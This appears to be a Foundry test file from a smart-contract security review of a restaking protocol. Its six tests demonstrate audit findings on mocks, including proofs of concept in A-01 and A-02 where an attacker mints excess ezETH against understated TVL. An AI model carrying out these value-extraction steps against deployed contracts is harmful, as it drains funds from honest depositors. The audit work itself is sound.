// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./ReviewABase.sol";

/// Safe-like proxy wallet: receive() delegatecalls an implementation (cold account access > 2300 gas).
contract WalletImpl {
    event Received(address from, uint256 v);
    receive() external payable { emit Received(msg.sender, msg.value); }
}

contract ProxyWallet {
    address public impl;
    constructor(address i) { impl = i; }
    function exec(address to, uint256 v, bytes calldata d) external returns (bytes memory r) {
        bool ok;
        (ok, r) = to.call{ value: v }(d);
        require(ok, "exec failed");
    }
    receive() external payable {
        (bool ok, ) = impl.delegatecall("");
        require(ok);
    }
}

contract ReviewATest is ReviewABase {
    // ------------------------------------------------------------------ A-01
    /// calculateTVLs prices every withdraw-queue token balance with collateralTokens[i] (the OD index)
    /// instead of collateralTokens[j]; token B's buffer is valued at token A's price.
    function test_A01_withdrawQueueBalanceValuedWithWrongTokenPrice() public {
        _depositA(alice, 100e18); // 10 A -> WQ buffer, 90 A -> OD
        _depositB(bob, 100e18); // 10 B -> WQ buffer, 90 B -> OD  (B = 1.5 ETH)

        assertEq(tokB.balanceOf(address(wq)), 10e18);
        uint256 trueValue = 100e18 * 1 + 150e18; // 100 A @1 + 100 B @1.5
        uint256 reported = _tvl();
        assertEq(trueValue, 250e18);
        assertEq(reported, 245e18, "WQ's 10 B valued at A's price (10) instead of 15");

        // Value transfer: a new depositor is minted against the understated TVL.
        uint256 supplyBefore = ez.totalSupply();
        uint256 minted = _depositA(attacker, 100e18);
        uint256 fair = (supplyBefore * 100e18) / trueValue;
        assertGt(minted, fair, "attacker minted more ezETH than fair share");
        emit log_named_uint("excess ezETH minted", minted - fair);
    }

    // ------------------------------------------------------------------ A-02
    /// getTokenBalanceFromStrategy tests queuedShares[address(this)] (never written) instead of
    /// queuedShares[token]: ERC20 shares in a queued EigenLayer withdrawal vanish from TVL.
    function test_A02_queuedErc20WithdrawalDropsOutOfTVL() public {
        _depositA(alice, 100e18); // supply 100, OD holds 90 A, WQ 10 A
        assertEq(_tvl(), 100e18);

        // routine operation: admin queues a 50 A withdrawal from EigenLayer (to refill the buffer)
        IERC20[] memory toks = new IERC20[](1);
        toks[0] = IERC20(address(tokA));
        uint256[] memory amts = new uint256[](1);
        amts[0] = 50e18;
        vm.prank(admin);
        od.queueWithdrawals(toks, amts);
        assertEq(od.queuedShares(address(tokA)), 50e18);
        assertEq(_tvl(), 50e18, "queued 50 A no longer counted");

        // attacker deposits 50 A while TVL is deflated
        uint256 minted = _depositA(attacker, 50e18);
        assertEq(minted, 100e18); // fair would be 33.33e18

        // admin completes the withdrawal; tokens are re-deposited, TVL restored
        IStrategy[] memory strats = new IStrategy[](1);
        strats[0] = IStrategy(address(stratA));
        uint256[] memory sh = new uint256[](1);
        sh[0] = 50e18;
        IDelegationManager.Withdrawal memory w = IDelegationManager.Withdrawal(
            address(od), address(0), address(od), 0, uint32(block.number), strats, sh
        );
        vm.prank(admin);
        od.completeQueuedWithdrawal(w, toks, 0);
        assertEq(_tvl(), 150e18);

        uint256 attackerValue = (_tvl() * ez.balanceOf(attacker)) / ez.totalSupply();
        uint256 aliceValue = (_tvl() * ez.balanceOf(alice)) / ez.totalSupply();
        assertEq(attackerValue, 75e18, "attacker: paid 50, owns 75");
        assertEq(aliceValue, 75e18, "alice: paid 100, owns 75");
    }

    // ------------------------------------------------------------------ A-03
    /// RestakeManager.deposit sends the whole amount to the buffer when _amount <= deficit and then
    /// calls operatorDelegator.deposit(token, 0), which reverts InvalidZeroInput.
    function test_A03_depositRevertsWhenAmountWithinBufferDeficit() public {
        assertEq(wq.getBufferDeficit(address(tokA)), 10e18);
        tokA.mint(alice, 5e18);
        vm.startPrank(alice);
        tokA.approve(address(rm), 5e18);
        vm.expectRevert(InvalidZeroInput.selector);
        rm.deposit(IERC20(address(tokA)), 5e18);
        // exactly the deficit also reverts
        tokA.mint(alice, 5e18);
        tokA.approve(address(rm), 10e18);
        vm.expectRevert(InvalidZeroInput.selector);
        rm.deposit(IERC20(address(tokA)), 10e18);
        vm.stopPrank();
        // so the buffer can never be filled by small deposits; a larger one works
        assertGt(_depositA(alice, 11e18), 0);
    }

    // ------------------------------------------------------------------ A-04
    /// completeQueuedWithdrawal holds the nonReentrant lock; EigenLayer sends the native ETH to the OD
    /// inside that call, and OD.receive() is also nonReentrant -> every native ETH withdrawal reverts.
    function test_A04_nativeEthWithdrawalCannotComplete() public {
        address pod = address(od.eigenPod());
        epm.setShares(address(od), 32e18);
        vm.deal(pod, 32 ether);

        IERC20[] memory toks = new IERC20[](1);
        toks[0] = IERC20(IS_NATIVE);
        uint256[] memory amts = new uint256[](1);
        amts[0] = 32e18;
        vm.prank(admin);
        od.queueWithdrawals(toks, amts);

        IStrategy[] memory strats = new IStrategy[](1);
        strats[0] = IStrategy(epm.BEACON_STRAT());
        uint256[] memory sh = new uint256[](1);
        sh[0] = 32e18;
        IDelegationManager.Withdrawal memory w = IDelegationManager.Withdrawal(
            address(od), address(0), address(od), 0, uint32(block.number), strats, sh
        );
        vm.prank(admin);
        vm.expectRevert();
        od.completeQueuedWithdrawal(w, toks, 0);

        assertEq(pod.balance, 32 ether, "ETH stuck in pod");
        assertEq(address(dq).balance, 0);
        assertEq(address(wq).balance, 0);

        // the ETH itself is acceptable to the OD outside the lock (proves the lock is the cause)
        vm.prank(address(epm));
        MockEigenPod(payable(pod)).withdrawRestakedBeaconChainETH(address(od), 32 ether);
        assertEq(pod.balance, 0);
    }

    // ------------------------------------------------------------------ A-05
    /// WithdrawQueue.claim pays ETH with transfer() (2300 gas). A Safe-like proxy wallet can request a
    /// withdrawal (ezETH locked) but can never claim it, and there is no claim-to-other-address path.
    function test_A05_contractWalletCannotClaimEth() public {
        ProxyWallet wallet = new ProxyWallet(address(new WalletImpl()));
        vm.deal(address(wallet), 20 ether);
        wallet.exec(address(rm), 20 ether, abi.encodeWithSignature("depositETH()"));
        assertEq(address(wq).balance, 10 ether); // buffer filled
        uint256 ezBal = ez.balanceOf(address(wallet));
        assertEq(ezBal, 20e18);

        wallet.exec(address(ez), 0, abi.encodeWithSignature("approve(address,uint256)", address(wq), 5e18));
        wallet.exec(address(wq), 0, abi.encodeWithSignature("withdraw(uint256,address)", 5e18, IS_NATIVE));
        assertEq(wq.getOutstandingWithdrawRequests(address(wallet)), 1);

        vm.warp(block.timestamp + 8 days);
        vm.expectRevert(bytes("exec failed"));
        wallet.exec(address(wq), 0, abi.encodeWithSignature("claim(uint256)", 0));

        assertEq(ez.balanceOf(address(wq)), 5e18, "ezETH locked in queue");
        assertEq(wq.getOutstandingWithdrawRequests(address(wallet)), 1);
        assertEq(wq.claimReserve(IS_NATIVE), 5 ether, "5 ETH reserved forever");
    }

    // ------------------------------------------------------------------ A-06
    /// WithdrawQueue.pause() exists ("Pause the contract") but withdraw() and claim() have no whenNotPaused.
    function test_A06_pauseDoesNotStopWithdrawOrClaim() public {
        vm.deal(alice, 20 ether);
        vm.prank(alice);
        rm.depositETH{ value: 20 ether }();

        vm.prank(admin);
        wq.pause();
        assertTrue(wq.paused());

        vm.startPrank(alice);
        ez.approve(address(wq), 5e18);
        wq.withdraw(5e18, IS_NATIVE);
        vm.warp(block.timestamp + 8 days);
        uint256 before = alice.balance;
        wq.claim(0);
        vm.stopPrank();
        assertEq(alice.balance - before, 5 ether, "claimed while paused");
    }
}
